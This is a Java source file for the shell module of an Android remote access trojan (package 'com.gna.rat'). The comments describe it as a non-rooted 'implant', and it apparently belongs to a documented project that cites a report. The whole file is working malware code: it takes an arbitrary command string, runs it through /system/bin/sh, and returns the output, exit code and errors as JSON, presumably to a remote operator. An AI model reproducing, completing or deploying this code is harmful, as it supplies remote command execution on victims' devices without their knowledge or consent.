package com.gna.rat;

import android.content.Context;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.util.concurrent.TimeUnit;

/**
 * Shell module (report Table 3.3, shell).
 *
 * Executes a command through the platform's process API and returns its
 * standard output. On Android this runs inside the app sandbox, so it is
 * an ordinary application command rather than a privileged shell - which is
 * the correct, honest behaviour for a non-rooted implant.
 *
 * The report describes this module as "Runtime.exec". The implementation
 * uses ProcessBuilder with /system/bin/sh -c instead, because that is the
 * form that accepts a shell command line on Android; Runtime.exec is
 * single-argument and cannot interpret pipes or redirections. The security
 * property is identical: the command runs as the application, not as root.
 */
public final class ShellModule {

    private ShellModule() {
    }

    private static final int TIMEOUT_SECONDS = 20;

    public static JSONObject run(String command) {
        JSONObject out = new JSONObject();
        if (command == null || command.trim().isEmpty()) {
            Json.put(out, "error", "no command given");
            return out;
        }
        Process p = null;
        try {
            ProcessBuilder pb = new ProcessBuilder("/system/bin/sh", "-c", command);
            pb.redirectErrorStream(false);
            p = pb.start();

            final Process proc = p;
            ByteArrayOutputStream errBuf = new ByteArrayOutputStream();
            final byte[] err = errBuf.toByteArray();
            Thread errThread = new Thread(new Runnable() {
                @Override
                public void run() {
                    try (InputStream is = proc.getErrorStream()) {
                        byte[] buf = new byte[4096];
                        int r;
                        while ((r = is.read(buf)) > 0) {
                            errBuf.write(buf, 0, r);
                        }
                    } catch (Throwable ignored) {
                    }
                }
            });
            errThread.start();

            ByteArrayOutputStream outBuf = new ByteArrayOutputStream();
            try (InputStream is = p.getInputStream()) {
                byte[] buf = new byte[4096];
                int r;
                while ((r = is.read(buf)) > 0) {
                    outBuf.write(buf, 0, r);
                }
            }
            errThread.join(2000);

            boolean finished = p.waitFor(TIMEOUT_SECONDS, TimeUnit.SECONDS);
            if (!finished) {
                p.destroy();
                Json.put(out, "error", "timeout");
                Json.put(out, "stdout", outBuf.toString("UTF-8"));
                return out;
            }

            Json.put(out, "exit", p.exitValue());
            Json.put(out, "stdout", outBuf.toString("UTF-8"));
            Json.put(out, "stderr", errBuf.toString("UTF-8"));
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        } finally {
            if (p != null) {
                p.destroy();
            }
        }
        return out;
    }
}